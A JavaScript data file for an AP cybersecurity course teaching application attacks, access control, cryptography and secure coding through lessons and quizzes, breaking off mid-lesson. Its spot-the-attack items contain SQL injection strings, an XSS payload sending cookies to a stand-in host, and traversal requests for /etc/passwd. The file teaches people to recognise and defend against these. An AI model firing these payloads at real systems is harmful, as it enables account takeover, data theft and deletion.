// AP Cybersecurity Classroom Edition · Unit 5: Securing Applications and Data. All writing is original CyberTeaches content.
// Format: see lessons/u1.js. Code with angle brackets goes in scenes or spot lines (escaped), never in q / a text.
(function(CY){
CY.lesson({
  id: '5.1', title: 'Application and Data Attacks', tagline: 'SQL injection, XSS, broken access control and data breaches',
  goal: 'Explain how attacks like SQL injection and cross-site scripting abuse untrusted input, and recognize them in input fields and logs.',
  learn: [
    { h: 'Never trust user input', html: `<p>Apps take input from people: search boxes, login forms, comments, web addresses. Many attacks work by typing <b>code</b> where the app expected <b>data</b>. If the app does not check its input, it may run the attacker's code.</p>` },
    { h: 'SQL injection', html: `<p>Many apps store data in a database and talk to it with <b>SQL</b>. If the app glues user input straight into a SQL command, an attacker can add their own commands.</p>
      <p>For example, typing <code>' OR 1=1 --</code> into a login box can turn the check "is the password right?" into "is 1 equal to 1?", which is always true. Attackers use SQL injection to log in without a password, read whole tables of data, or delete them.</p>`,
      scene: { log: ['Normal:   SELECT * FROM users WHERE name = \'maya\' AND pw = \'********\'', 'Attack:   SELECT * FROM users WHERE name = \'\' OR 1=1 --\' AND pw = \'\'', '          (everything after -- is ignored, and 1=1 is always true)'] } },
    { h: 'Cross-site scripting (XSS)', html: `<p><b>XSS</b> puts a <b>script</b> into a web page so it runs in <b>other users' browsers</b>. For example, an attacker posts a comment containing <code>&lt;script&gt;...&lt;/script&gt;</code>. Everyone who views the comment runs that script, which can steal their session cookie and take over their account.</p>`,
      tip: 'SQL injection attacks the database (server side). XSS attacks other users\' browsers (client side).' },
    { h: 'Other app and data weaknesses', html: `<ul><li><b>Broken access control:</b> changing <code>?student=1042</code> to <code>?student=1043</code> in the address bar shows another student's grades.</li><li><b>Directory traversal:</b> using <code>../</code> in a file path to reach files outside the allowed folder.</li><li><b>Outdated libraries:</b> apps built on old code with known holes.</li><li><b>Misconfiguration:</b> a cloud storage folder left public, or error messages that reveal secrets.</li><li><b>Data breach:</b> sensitive data is accessed or stolen by someone without permission.</li></ul>` }
  ],
  vocab: [['input', 'data a person types or sends into an app', 'entrada'], ['SQL injection', 'typing database commands into an input box', 'inyección SQL'],
    ['database', 'an organized place where an app stores data', 'base de datos'], ['cross-site scripting (XSS)', 'putting a script into a page so it runs for other users', 'secuencia de comandos en sitios cruzados'],
    ['access control', 'rules about who can see or change data', 'control de acceso'], ['data breach', 'when private data is seen or stolen without permission', 'filtración de datos'],
    ['directory traversal', 'using ../ to reach files outside the allowed folder', 'recorrido de directorios']],
  frames: ['This input is an attack because ___.', 'The app trusted ___ when it should have ___.', 'This attack harms ___ (confidentiality, integrity or availability).'],
  recap: 'Untrusted input is the root of many attacks. SQL injection targets the database, XSS targets other users\' browsers, and broken access control lets users see data that is not theirs.',
  challenges: [
    { t: 'mc', q: 'What do SQL injection and cross-site scripting have in common?', a: ['Both put code into input the app trusted', 'Both need physical access to a server', 'Both are types of Wi-Fi attacks', 'Both only work on phones'], c: 0,
      why: 'Both are injection attacks: the attacker types code where the app expected plain data.' },
    { t: 'spot', title: 'Login form attempts', mono: true, q: 'Tap each username someone typed that is a SQL injection attempt.',
      lines: ['maya.rivera', '\' OR 1=1 --', 'jlee2027', 'admin\' --', 'sam_ortiz', '\'; DROP TABLE students; --'],
      c: [1, 3, 5], hint: 'Look for quote marks, SQL words and the -- comment sign.',
      why: 'Quotes, OR 1=1, DROP TABLE and -- are SQL tricks to change the command. The others are normal usernames.' },
    { t: 'spot', title: 'Comment box', mono: true, q: 'Tap each comment that is a cross-site scripting attempt.',
      lines: ['Great game last night!', '<script>fetch("//evil.site/?c="+document.cookie)</script>', 'Can we get the homework link?', '<img src=x onerror="alert(document.cookie)">', 'See you at practice :)'],
      c: [1, 3], hint: 'Look for HTML tags that run JavaScript.',
      why: 'A script tag and an image with an onerror script both try to run code in other readers\' browsers.' },
    { t: 'sort', q: 'Which attack is each one?', bins: ['SQL injection', 'XSS', 'Broken access control'],
      items: [['Typing a database command into the search box to dump the user table', 0], ['Posting a comment with a script that steals viewers\' cookies', 1], ['Changing the student number in the web address to see someone else\'s grades', 2], ['Logging in with a username that makes the password check always true', 0], ['A forum profile with code that runs when others view it', 1], ['A regular user opening the admin page just by typing its address', 2]],
      why: 'Database commands = SQL injection. Scripts running for other users = XSS. Seeing or doing things you should not be allowed to = broken access control.' },
    { t: 'mc', q: 'A student changes the address bar from report.php?id=1042 to report.php?id=1043 and sees another student\'s report card. What is the weakness?', a: ['Broken access control', 'A weak Wi-Fi password', 'A DDoS attack', 'Phishing'], c: 0,
      why: 'The app never checked whether this user may see record 1043. That is broken access control.' },
    { t: 'mc', q: 'XSS attacks mainly run their code in…', a: ['Other users\' web browsers', 'The database server', 'The Wi-Fi router', 'The printer'], c: 0,
      why: 'The injected script is sent to and runs in every visitor\'s browser.' },
    { t: 'type', q: 'Typing database commands into an input box to trick an app is called SQL ___. Type the missing word.', ans: ['injection'], ph: 'one word',
      hint: 'The attacker "injects" code.', why: 'SQL injection inserts SQL commands into input the app trusted.' },
    { t: 'spot', title: 'Web server log', mono: true, q: 'Tap each request that is a directory traversal attempt.',
      lines: ['GET /files?name=lab3_worksheet.pdf', 'GET /files?name=../../../etc/passwd', 'GET /files?name=syllabus.docx', 'GET /files?name=..%2F..%2Fconfig%2Fdb_password.txt', 'GET /images/logo.png'],
      c: [1, 3], hint: 'Look for ../ (sometimes written as ..%2F) climbing out of the folder.',
      why: '../ climbs up out of the allowed folder to reach system and secret files. %2F is just an encoded slash.' },
    { t: 'multi', q: 'Which situations are data breaches? Choose all that apply.', a: ['An attacker downloads 50,000 student records', 'A cloud folder of medical files is left public and strangers open it', 'A worker emails a spreadsheet of SSNs to the wrong person outside the company', 'A website is slow for one hour', 'A student forgets their password'],
      c: [0, 1, 2], why: 'A breach is sensitive data seen or taken without permission, whether by an attack or a mistake.' },
    { t: 'sort', q: 'Which part of the CIA triad does each attack mainly harm?', bins: ['Confidentiality', 'Integrity', 'Availability'],
      items: [['SQL injection that reads every password hash', 0], ['SQL injection that changes grades', 1], ['SQL injection that deletes the students table', 2], ['XSS that steals login cookies', 0]],
      why: 'Reading data = confidentiality, changing it = integrity, deleting it so nobody can use it = availability.' },
    { t: 'order', q: 'Put this SQL injection attack in order.', items: ['The attacker finds a login form', 'They type \' OR 1=1 -- as the username', 'The app adds the input straight into its SQL command', 'The database treats the check as always true', 'The attacker is logged in without a password'],
      why: 'The attack works only because the app put untrusted input straight into the command.' },
    { t: 'mc', q: 'AP-style: What is the root cause of most injection attacks?', a: ['The app trusts user input without checking it', 'The server is too slow', 'Users choose long passwords', 'The website uses HTTPS'], c: 0,
      why: 'Injection happens when input is treated as code. The fix is to check input and keep it separate from commands (next lessons).' }
  ],
  teacher: { classwork: { D: [   // teacher kit removed (tools/apcyber/lessons.js); only the review questions stay
    {"q":"Which attack runs code in other users' browsers?","a":["Cross-site scripting","SQL injection","DDoS","Port scan"],"c":0},
    {"q":"The input ' OR 1=1 -- is a sign of…","a":["SQL injection","Phishing","Tailgating","Brute force"],"c":0},
    {"q":"Changing id=10 to id=11 in a URL and seeing someone else's data is…","a":["Broken access control","Encryption","Hashing","A firewall"],"c":0},
    {"q":"What is the root cause of most injection attacks?","a":["Trusting user input","Slow servers","Long passwords","Too many backups"],"c":0}
  ] } }
});

CY.lesson({
  id: '5.2', title: 'Access Controls', tagline: 'Data classification, authorization, RBAC, least privilege and separation of duties',
  goal: 'Classify data by sensitivity and design access controls using roles, least privilege and separation of duties.',
  learn: [
    { h: 'Authentication vs. authorization', html: `<ul><li><b>Authentication:</b> proving who you are (Unit 4).</li><li><b>Authorization:</b> deciding what you are allowed to do once you are in.</li></ul><p>A student and a teacher can both log in to the gradebook (authentication), but only the teacher may change grades (authorization).</p>`,
      tip: 'AuthN = who are you? AuthZ = what may you do?' },
    { h: 'Classify the data first', html: `<p><b>Data classification</b> labels data by how much harm it would cause if leaked. A school might use:</p>`,
      scene: { table: [['Label', 'Examples', 'Who may see it'], ['Public', 'Lunch menu, sports schedule', 'Anyone'], ['Internal', 'Staff meeting notes, lesson plans', 'Staff'], ['Confidential', 'Grades, attendance, home addresses', 'Only people who need it'], ['Restricted', 'Health records, SSNs, special education files', 'A very small group, with logging']] },
      tip: 'The more sensitive the label, the stronger the controls: encryption, MFA, logging and fewer people.' },
    { h: 'Access control models and principles', html: `<ul><li><b>Role-based access control (RBAC):</b> permissions go to roles (student, teacher, counselor, admin), and people get roles. Easy to manage for thousands of users.</li><li><b>Least privilege:</b> give only the access needed for the job, nothing extra.</li><li><b>Need to know:</b> even with a high role, see only the data your task needs.</li><li><b>Separation of duties:</b> split important tasks so no one person can do them alone (one person requests a payment, another approves it).</li><li><b>Access reviews:</b> check regularly and remove access people no longer need.</li></ul>` },
    { h: 'Managerial controls for data', html: `<ul><li><b>Data handling policy:</b> how each label may be stored, shared and destroyed.</li><li><b>Privacy laws:</b> in the US, FERPA protects student education records and HIPAA protects health records.</li><li><b>Data retention:</b> keep data only as long as needed, then destroy it safely.</li></ul>` }
  ],
  vocab: [['authorization', 'deciding what a user is allowed to do', 'autorización'], ['data classification', 'labeling data by how sensitive it is', 'clasificación de datos'],
    ['role-based access control', 'giving permissions to roles instead of to each person', 'control de acceso basado en roles'], ['least privilege', 'only the access needed for the job', 'mínimo privilegio'],
    ['separation of duties', 'splitting a task so one person cannot do it alone', 'separación de funciones'], ['permission', 'what an account is allowed to do', 'permiso'],
    ['confidential', 'private data only certain people may see', 'confidencial']],
  frames: ['This data is ___ because ___.', 'The ___ role should be able to ___ but not ___.', 'Separation of duties stops ___.'],
  recap: 'Authentication = who you are; authorization = what you may do. Classify data, give permissions to roles, follow least privilege, split critical duties and review access often.',
  challenges: [
    { t: 'mc', q: 'A student logs in to the gradebook but cannot change any grades. Which control is stopping them?', a: ['Authorization', 'Authentication', 'Encryption', 'A firewall'], c: 0,
      why: 'The student was authenticated (logged in) but is not authorized to edit grades.' },
    { t: 'sort', q: 'Classify each piece of school data.', bins: ['Public', 'Internal', 'Confidential'],
      items: [['The basketball schedule', 0], ['A student\'s report card', 2], ['Staff meeting notes', 1], ['The lunch menu', 0], ['Students\' home addresses', 2], ['The teacher duty schedule', 1]],
      why: 'Public = safe for anyone. Internal = staff only. Confidential = harm if leaked, so only those who need it.' },
    { t: 'mc', q: 'A district gives permissions to "Teacher", "Counselor" and "Student" roles, then assigns each person a role. What model is this?', a: ['Role-based access control (RBAC)', 'Separation of duties', 'Defense in depth', 'Data retention'], c: 0,
      why: 'RBAC ties permissions to roles, so thousands of people can be managed easily.' },
    { t: 'sort', q: 'With least privilege, should this role have this access?', bins: ['Yes', 'No'],
      items: [['Teacher: edit grades for their own classes', 0], ['Teacher: edit grades for every class in the school', 1], ['Student: view their own grades', 0], ['Student: view the whole class roster with addresses', 1], ['Nurse: view health records', 0], ['Cafeteria worker: view health records (except allergies)', 1]],
      why: 'Least privilege gives exactly what the job needs. (Cafeteria staff may need allergy information, but not full health records.)' },
    { t: 'mc', q: 'At a company, one employee can both create a new vendor and approve payments to it. What is missing?', a: ['Separation of duties', 'Encryption', 'A guest network', 'Antivirus'], c: 0,
      why: 'If one person can create and pay a vendor, they could pay a fake vendor. Splitting the tasks stops this.' },
    { t: 'spot', title: 'Access review', q: 'Tap each account that should have its access removed or reduced.',
      lines: ['Ms. Ortiz (math teacher): edit grades for her 5 classes', 'Mr. Chen (left the district in June): full gradebook access', 'Jordan (student aide last year): still in the "Office Staff" role', 'Dr. Hill (school nurse): health records', 'Coach Ray: edit grades for every class in the school', 'Ms. Patel (counselor): view grades and attendance for her students'],
      c: [1, 2, 4], hint: 'Look for people who left, changed jobs or have more than their job needs.',
      why: 'Mr. Chen left, Jordan\'s job ended, and Coach Ray has far more access than he needs. The others match their jobs.' },
    { t: 'type', q: 'Giving users only the access they need to do their job is the principle of least ___. Type the missing word.', ans: ['privilege'], ph: 'one word',
      hint: 'Privilege means a special right or permission.', why: 'Least privilege limits the damage from a mistake or a stolen account.' },
    { t: 'mc', q: 'Which US law protects students\' education records?', a: ['FERPA', 'HIPAA', 'WPA3', 'HTTPS'], c: 0,
      why: 'FERPA protects education records. HIPAA protects health records.' },
    { t: 'multi', q: 'An attacker steals a student\'s password. Which controls limit the damage? Choose all that apply.', a: ['Least privilege (the student cannot edit grades)', 'RBAC with a limited student role', 'Restricted data visible only to a few staff', 'Giving every account admin rights', 'Sharing one account for the whole class'],
      c: [0, 1, 2], why: 'Good authorization means a stolen low-level account can only reach a little data.' },
    { t: 'order', q: 'Put these data labels in order from least sensitive to most sensitive.', items: ['Public', 'Internal', 'Confidential', 'Restricted'],
      why: 'Each level up causes more harm if leaked, so it gets stronger controls.' },
    { t: 'mc', q: 'A counselor can see grades for all 2,000 students, but she only works with 300 of them. Which principle says she should only see those 300?', a: ['Need to know', 'Defense in depth', 'Availability', 'Hashing'], c: 0,
      why: 'Need to know limits access to the data a person\'s task actually requires.' },
    { t: 'mc', q: 'AP-style: Which control best prevents one employee from secretly sending money to a fake company?', a: ['Require one person to request a payment and a different person to approve it', 'Encrypt the payment database', 'Install antivirus on the accounting computer', 'Use a longer Wi-Fi password'], c: 0,
      why: 'Separation of duties means fraud would need two people working together.' }
  ],
  teacher: { classwork: { D: [   // teacher kit removed (tools/apcyber/lessons.js); only the review questions stay
    {"q":"Deciding what a logged-in user may do is…","a":["Authorization","Authentication","Encryption","Hashing"],"c":0},
    {"q":"Report cards should be labeled…","a":["Confidential","Public","Internal for all staff","Not labeled"],"c":0},
    {"q":"Splitting a task so one person cannot finish it alone is…","a":["Separation of duties","RBAC","Least privilege","Data retention"],"c":0},
    {"q":"Which law protects student education records?","a":["FERPA","HIPAA","GDPR only","No law"],"c":0}
  ] } }
});

CY.lesson({
  id: '5.3', title: 'Protecting Data with Cryptography', tagline: 'Plaintext, ciphertext, keys, symmetric encryption and AES',
  goal: 'Explain how symmetric encryption protects stored data, use a simple cipher, and explain why key length and AES matter.',
  learn: [
    { h: 'Encryption basics', html: `<ul><li><b>Plaintext:</b> readable data ("MEET AT NOON").</li><li><b>Ciphertext:</b> scrambled data ("PHHW DW QRRQ").</li><li><b>Cipher:</b> the method (algorithm) used to scramble it.</li><li><b>Key:</b> the secret that controls the scrambling. Without the key, the ciphertext is useless.</li></ul>
      <p><b>Encrypting</b> turns plaintext into ciphertext; <b>decrypting</b> turns it back. Encryption protects <b>confidentiality</b>.</p>` },
    { h: 'A classic cipher: Caesar', html: `<p>The <b>Caesar cipher</b> shifts every letter by the same number. With a key of 3: A→D, B→E, C→F... so CAT becomes FDW.</p>
      <p>It is easy to break: there are only 25 possible keys (try them all = <b>brute force</b>), and common letters like E show up often (<b>frequency analysis</b>).</p>`,
      scene: { table: [['Plain', 'A', 'B', 'C', 'D', 'E', 'H', 'L', 'O', 'S', 'T'], ['Key 3', 'D', 'E', 'F', 'G', 'H', 'K', 'O', 'R', 'V', 'W']] } },
    { h: 'Symmetric encryption today', html: `<p><b>Symmetric</b> encryption uses the <b>same key</b> to encrypt and decrypt. It is fast, so it protects large amounts of data:</p>
      <ul><li><b>Data at rest:</b> full-disk encryption, encrypted databases and backups.</li><li><b>AES</b> (Advanced Encryption Standard) is the modern standard, with 128-bit or 256-bit keys.</li></ul>
      <p>The <b>key space</b> is the number of possible keys. Each extra bit doubles it. A 256-bit key has more possible keys than there are atoms in the observable universe, so brute force is impossible.</p>`,
      tip: 'The hard part of symmetric encryption is sharing the key safely. That problem is solved by asymmetric cryptography (next lesson).' },
    { h: 'Encryption vs. hashing', html: `<ul><li><b>Encryption</b> is two-way: with the key, you get the original back.</li><li><b>Hashing</b> is one-way: you can never get the original back. It is used to check passwords and file integrity.</li></ul>` }
  ],
  vocab: [['plaintext', 'readable data before encryption', 'texto plano'], ['ciphertext', 'scrambled data after encryption', 'texto cifrado'],
    ['key', 'the secret that locks and unlocks encrypted data', 'clave'], ['symmetric encryption', 'one shared key to encrypt and decrypt', 'cifrado simétrico'],
    ['AES', 'the modern standard for symmetric encryption', 'AES (estándar de cifrado avanzado)'], ['key space', 'how many possible keys there are', 'espacio de claves'],
    ['data at rest', 'stored data, like files on a drive', 'datos en reposo']],
  frames: ['The plaintext ___ becomes the ciphertext ___.', 'This is symmetric because ___.', 'A longer key is safer because ___.'],
  recap: 'Plaintext + key + cipher = ciphertext. Symmetric = one shared key, fast, used for data at rest (AES). Longer keys mean a bigger key space. Hashing is one-way; encryption is two-way.',
  challenges: [
    { t: 'type', q: 'Use a Caesar cipher with a key of 3 (A→D, B→E, C→F...) to encrypt the word CAT. Type the ciphertext.', ans: ['FDW', 'fdw'], ph: '3 letters',
      hint: 'C→F, A→D, T→W.', why: 'Each letter shifts 3 places forward: C→F, A→D, T→W.' },
    { t: 'type', q: 'This message was encrypted with a Caesar key of 3: KHOOR. Decrypt it (shift each letter back 3). Type the plaintext.', ans: ['HELLO', 'hello'], ph: '5 letters',
      hint: 'K→H, H→E, O→L...', why: 'Shifting back 3 gives K→H, H→E, O→L, O→L, R→O = HELLO.' },
    { t: 'sort', q: 'Plaintext or ciphertext?', bins: ['Plaintext', 'Ciphertext'],
      items: [['Meet at the library at 3', 0], ['8f3a9c1e77b2d04a', 1], ['PHHW DW QRRQ', 1], ['Your password reset code is 4821', 0]],
      why: 'Plaintext is readable. Ciphertext looks scrambled until it is decrypted with the key.' },
    { t: 'mc', q: 'Why is the Caesar cipher easy to break?', a: ['There are only 25 possible keys to try', 'It uses a 256-bit key', 'It needs two keys', 'It cannot encrypt letters'], c: 0,
      why: 'With so few keys, an attacker can try them all in seconds (brute force).' },
    { t: 'mc', q: 'In symmetric encryption, how many keys are used?', a: ['One shared key to encrypt and decrypt', 'A public key and a private key', 'No key at all', 'A new key for every letter, thrown away'], c: 0,
      why: 'Symmetric means the same key on both sides.' },
    { t: 'mc', q: 'Which is the modern standard symmetric cipher used for disks, files and Wi-Fi?', a: ['AES', 'Caesar', 'SQL', 'DNS'], c: 0,
      why: 'AES is fast, strong and used almost everywhere for symmetric encryption.' },
    { t: 'order', q: 'Put these key sizes in order from easiest to brute force to hardest.', items: ['Caesar cipher (25 keys)', '40-bit key', '128-bit key', '256-bit key'],
      why: 'Every extra bit doubles the number of possible keys, so longer keys are much harder to brute force.' },
    { t: 'sort', q: 'Encryption or hashing?', bins: ['Encryption (two-way)', 'Hashing (one-way)'],
      items: [['Protecting a laptop drive so the owner can read it later', 0], ['Storing passwords so the site can check them but never read them', 1], ['Sending a secret file you want your friend to open', 0], ['Checking that a downloaded file was not changed', 1]],
      why: 'Use encryption when someone needs the original back. Use hashing to check without ever reversing.' },
    { t: 'mc', q: 'A school backs up student records to a cloud drive. Which control best protects the backup if the cloud account is breached?', a: ['Encrypt the backup with AES before uploading', 'Name the file "nothing_important"', 'Upload it twice', 'Use a slower internet connection'], c: 0,
      why: 'Encrypted data at rest stays unreadable without the key, even if attackers download it.' },
    { t: 'multi', q: 'Which are examples of data at rest? Choose all that apply.', a: ['Files saved on a laptop drive', 'A database on a server', 'A backup on an external drive', 'A video call happening right now', 'A web page loading over the internet'],
      c: [0, 1, 2], why: 'Data at rest is stored. Calls and page loads are data in transit.' },
    { t: 'mc', q: 'What is the biggest challenge with symmetric encryption?', a: ['Sharing the secret key safely with the other person', 'It is too slow for large files', 'It cannot be used on phones', 'It only works with short words'], c: 0,
      why: 'Anyone who gets the shared key can decrypt everything. Asymmetric cryptography helps solve key sharing.' },
    { t: 'mc', q: 'AP-style: An attacker steals an AES-256 encrypted drive but not the key. What is most likely?', a: ['The attacker cannot read the data in any practical amount of time', 'The attacker reads it in minutes by trying every key', 'The data is automatically deleted', 'The attacker can read it if they rename the files'], c: 0,
      why: 'A 256-bit key space is far too large to brute force. Protecting the key is what matters.' }
  ],
  teacher: { classwork: { D: [   // teacher kit removed (tools/apcyber/lessons.js); only the review questions stay
    {"q":"Scrambled data after encryption is called…","a":["Ciphertext","Plaintext","A hash table","A port"],"c":0},
    {"q":"Symmetric encryption uses…","a":["One shared key","A public and private key pair","No key","Only passwords"],"c":0},
    {"q":"Which is the modern symmetric standard?","a":["AES","Caesar","HTTP","FTP"],"c":0},
    {"q":"Which can NOT be reversed to get the original data?","a":["Hashing","AES encryption","Caesar cipher","Symmetric encryption"],"c":0}
  ] } }
});

CY.lesson({
  id: '5.4', title: 'Asymmetric Cryptography', tagline: 'Public and private keys, digital signatures, certificates and HTTPS',
  goal: 'Explain how public and private key pairs encrypt and sign, and how certificates and HTTPS use them to protect data in transit.',
  learn: [
    { h: 'A key pair', html: `<p><b>Asymmetric</b> (public key) cryptography uses two keys that work as a pair:</p>
      <ul><li>The <b>public key</b> can be shared with anyone.</li><li>The <b>private key</b> is kept secret by its owner, always.</li></ul>
      <p>What one key locks, only the other key in the pair can unlock.</p>`,
      tip: 'Think of a mailbox: anyone can drop a letter in the slot (public key), but only the owner has the key to open it (private key).' },
    { h: 'Two jobs: secrecy and signatures', html: `<ul><li><b>Encrypt for secrecy:</b> to send Maya a secret, encrypt with <b>Maya's public key</b>. Only <b>Maya's private key</b> can decrypt it.</li><li><b>Sign for proof:</b> Maya signs with <b>her private key</b>. Anyone can check the signature with <b>her public key</b>. A valid <b>digital signature</b> proves the message came from Maya (<b>authenticity</b>), was not changed (<b>integrity</b>), and she cannot deny sending it (<b>non-repudiation</b>).</li></ul>`,
      scene: { table: [['Goal', 'Sender uses', 'Receiver uses'], ['Keep it secret', "Receiver's PUBLIC key", "Receiver's PRIVATE key"], ['Prove who sent it', "Sender's PRIVATE key (sign)", "Sender's PUBLIC key (verify)"]] } },
    { h: 'Certificates and HTTPS', html: `<p>How do you know a public key really belongs to your bank? A <b>digital certificate</b> links a public key to a name (like bank.com), and is signed by a trusted <b>certificate authority (CA)</b>.</p>
      <p><b>HTTPS</b> (TLS) uses both kinds of cryptography: your browser checks the site's certificate, uses asymmetric cryptography to agree on a fresh <b>symmetric</b> session key, and then encrypts the rest of the visit with that fast symmetric key. This protects <b>data in transit</b>.</p>`,
      tip: 'A certificate warning in your browser can mean an on-path attacker or a fake site. Do not click through it.' }
  ],
  vocab: [['asymmetric encryption', 'encryption with a public and private key pair', 'cifrado asimétrico'], ['public key', 'the key you share with anyone', 'clave pública'],
    ['private key', 'the key only the owner keeps', 'clave privada'], ['digital signature', 'proof of who sent a message and that it was not changed', 'firma digital'],
    ['certificate', 'a file that links a public key to an identity', 'certificado'], ['certificate authority', 'a trusted group that signs certificates', 'autoridad de certificación'],
    ['data in transit', 'data moving across a network', 'datos en tránsito']],
  frames: ['To keep it secret, use the ___ key of the ___.', 'A digital signature proves ___.', 'HTTPS uses asymmetric keys to ___ and symmetric keys to ___.'],
  recap: 'Encrypt with the receiver\'s public key; only their private key decrypts. Sign with your private key; anyone verifies with your public key. Certificates prove whose key it is, and HTTPS uses both kinds of cryptography.',
  challenges: [
    { t: 'mc', q: 'Jordan wants to send Maya a secret message only she can read. Which key should Jordan encrypt with?', a: ['Maya\'s public key', 'Maya\'s private key', 'Jordan\'s public key', 'Jordan\'s private key'], c: 0,
      why: 'Anyone can use Maya\'s public key to lock a message, but only Maya\'s private key can unlock it.' },
    { t: 'mc', q: 'Maya wants to prove a message really came from her. Which key does she sign it with?', a: ['Her own private key', 'Her own public key', 'Jordan\'s public key', 'Jordan\'s private key'], c: 0,
      why: 'Only Maya has her private key, so a signature made with it proves she sent the message. Others verify it with her public key.' },
    { t: 'sort', q: 'Share it or keep it secret?', bins: ['Share with anyone', 'Never share'],
      items: [['Your public key', 0], ['Your private key', 1], ['A website\'s certificate', 0], ['The private key on the web server', 1]],
      why: 'Public keys and certificates are meant to be shared. Private keys must stay secret or the whole system fails.' },
    { t: 'sort', q: 'Which key is used for each step?', bins: ['Public key', 'Private key'],
      items: [['Encrypting a message TO someone', 0], ['Decrypting a message sent to you', 1], ['Signing a message you send', 1], ['Verifying someone else\'s signature', 0]],
      why: 'Secrecy: lock with their public key, unlock with their private key. Signatures: sign with your private key, verify with your public key.' },
    { t: 'mc', q: 'What does a valid digital signature prove? Choose the best answer.', a: ['Who sent the message and that it was not changed', 'That the message was sent quickly', 'That the message is short', 'That nobody else read it'], c: 0,
      why: 'Signatures give authenticity and integrity (and non-repudiation). They do not hide the message; encryption does that.' },
    { t: 'mc', q: 'What is the job of a certificate authority (CA)?', a: ['To vouch that a public key belongs to a certain website or person', 'To store everyone\'s private keys', 'To block websites', 'To create passwords'], c: 0,
      why: 'A CA signs certificates, so browsers can trust that bank.com\'s public key really belongs to bank.com.' },
    { t: 'order', q: 'Put the steps of starting an HTTPS connection in order.', items: ['Your browser connects to the website', 'The website sends its certificate', 'The browser checks the certificate is signed by a trusted CA', 'Browser and site use asymmetric cryptography to agree on a session key', 'The rest of the visit is encrypted with the symmetric session key'],
      why: 'Check identity first, then safely agree on a fast symmetric key, then use it for the whole visit.' },
    { t: 'mc', q: 'Why does HTTPS switch to a symmetric key after the start of the connection?', a: ['Symmetric encryption is much faster for lots of data', 'Asymmetric keys stop working after one minute', 'Symmetric keys need no secret', 'The website runs out of public keys'], c: 0,
      why: 'Asymmetric cryptography solves key sharing; symmetric encryption is fast for the actual data.' },
    { t: 'type', q: 'The key in a pair that you share with anyone is the ___ key. Type the missing word.', ans: ['public'], ph: 'one word',
      hint: 'The opposite of private.', why: 'Public keys are shared; private keys are never shared.' },
    { t: 'mc', q: 'Your browser shows "Your connection is not private. The certificate is not valid" on your bank\'s website at a coffee shop. What should you do?', a: ['Do not continue; it could be an on-path attack or a fake site', 'Click "continue anyway"', 'Type your password faster', 'Turn off the warning forever'], c: 0,
      why: 'Certificate errors can mean someone is intercepting the connection. Leave and try from a trusted network.' },
    { t: 'multi', q: 'Which are true about asymmetric cryptography? Choose all that apply.', a: ['It uses a public and private key pair', 'It helps two people share a secret key over the internet', 'It is used for digital signatures', 'Both people must already share the same secret key', 'The private key should be emailed to friends'],
      c: [0, 1, 2], why: 'Key pairs solve key sharing and enable signatures. No shared secret is needed in advance, and private keys are never shared.' },
    { t: 'mc', q: 'AP-style: A software company signs its updates. What does checking the signature protect against?', a: ['Installing an update that was changed or faked by an attacker', 'Slow downloads', 'Running out of storage', 'Weak Wi-Fi passwords'], c: 0,
      why: 'A valid signature from the company\'s private key proves the update is authentic and unchanged.' }
  ],
  teacher: { classwork: { D: [   // teacher kit removed (tools/apcyber/lessons.js); only the review questions stay
    {"q":"To send Ana a secret, encrypt with…","a":["Ana's public key","Ana's private key","Your public key","No key"],"c":0},
    {"q":"A digital signature is made with the sender's…","a":["Private key","Public key","Password hash","Certificate authority"],"c":0},
    {"q":"Who signs website certificates?","a":["A certificate authority","The user","The Wi-Fi router","The browser"],"c":0},
    {"q":"After the start, HTTPS encrypts the data with…","a":["A symmetric session key","The private key only","A Caesar cipher","Nothing"],"c":0}
  ] } }
});

CY.lesson({
  id: '5.5', title: 'Protecting Applications', tagline: 'Input validation, parameterized queries, output encoding, patching and secure design',
  goal: 'Choose the right defense for each application attack, and explain how secure design, testing and patching keep apps safe.',
  learn: [
    { h: 'Defend against injection', html: `<ul><li><b>Input validation:</b> check that input matches what is expected (a zip code is 5 digits, an age is a number from 5 to 120). Prefer an <b>allow list</b> of what is OK over trying to block every bad thing.</li><li><b>Parameterized queries</b> (prepared statements): the app sends the SQL command and the user's input <b>separately</b>, so the database treats input only as data, never as code. This is the main fix for <b>SQL injection</b>.</li><li><b>Output encoding:</b> before showing user input on a page, turn special characters like <code>&lt;</code> into harmless text (<code>&amp;lt;</code>), so a script is displayed instead of run. This is the main fix for <b>XSS</b>.</li></ul>`,
      scene: { log: ['UNSAFE:  query = "SELECT * FROM users WHERE name = \'" + input + "\'"', 'SAFE:    query = "SELECT * FROM users WHERE name = ?"   run(query, [input])'] },
      tip: 'Validation checks input on the way in. Encoding makes output safe on the way out. Parameterized queries keep data and code apart.' },
    { h: 'Fix access control and errors', html: `<ul><li>Check <b>authorization on the server for every request</b> (does this user own record 1043?), not just by hiding buttons.</li><li>Show <b>generic error messages</b> to users ("Something went wrong") and keep details in logs. Detailed errors can reveal database names and code.</li><li>Lock accounts or slow down after repeated failed logins (<b>rate limiting</b>).</li></ul>` },
    { h: 'Build security in', html: `<ul><li><b>Secure by design:</b> plan security from the start, not at the end.</li><li><b>Patch management:</b> keep the app's libraries and frameworks updated.</li><li><b>Secrets management:</b> never put passwords or API keys in code or public repositories.</li><li><b>Testing:</b> code reviews, automated security scanners, and penetration tests.</li><li><b>Backups</b> of app data so it can be restored after an attack.</li></ul>` }
  ],
  vocab: [['input validation', 'checking that input is what the app expects', 'validación de entradas'], ['allow list', 'a list of what is allowed; everything else is blocked', 'lista de permitidos'],
    ['parameterized query', 'a database command that keeps user input separate as data', 'consulta parametrizada'], ['output encoding', 'turning special characters into safe text before showing them', 'codificación de salida'],
    ['secure by design', 'planning security from the start', 'seguro desde el diseño'], ['library', 'code written by others that an app uses', 'biblioteca (de código)'],
    ['penetration test', 'an approved attack to find weaknesses', 'prueba de penetración']],
  frames: ['The best defense against ___ is ___.', 'This input should be rejected because ___.', 'The app should check ___ on the server.'],
  recap: 'Validate input (allow lists), use parameterized queries for SQL, encode output for XSS, check authorization on every request, keep libraries patched, hide secrets, test, and back up.',
  challenges: [
    { t: 'sort', q: 'Match each attack to its best defense.', bins: ['Parameterized queries', 'Output encoding', 'Server-side authorization check'],
      items: [['SQL injection in the login form', 0], ['A script hidden in a forum comment', 1], ['Changing id=1042 to id=1043 to see another student\'s grades', 2]],
      why: 'Parameterized queries stop SQL injection, output encoding stops XSS, and checking ownership on the server stops broken access control.' },
    { t: 'mc', q: 'Which is the main fix for SQL injection?', a: ['Parameterized queries (prepared statements)', 'A longer Wi-Fi password', 'A faster database server', 'Hiding the login page'], c: 0,
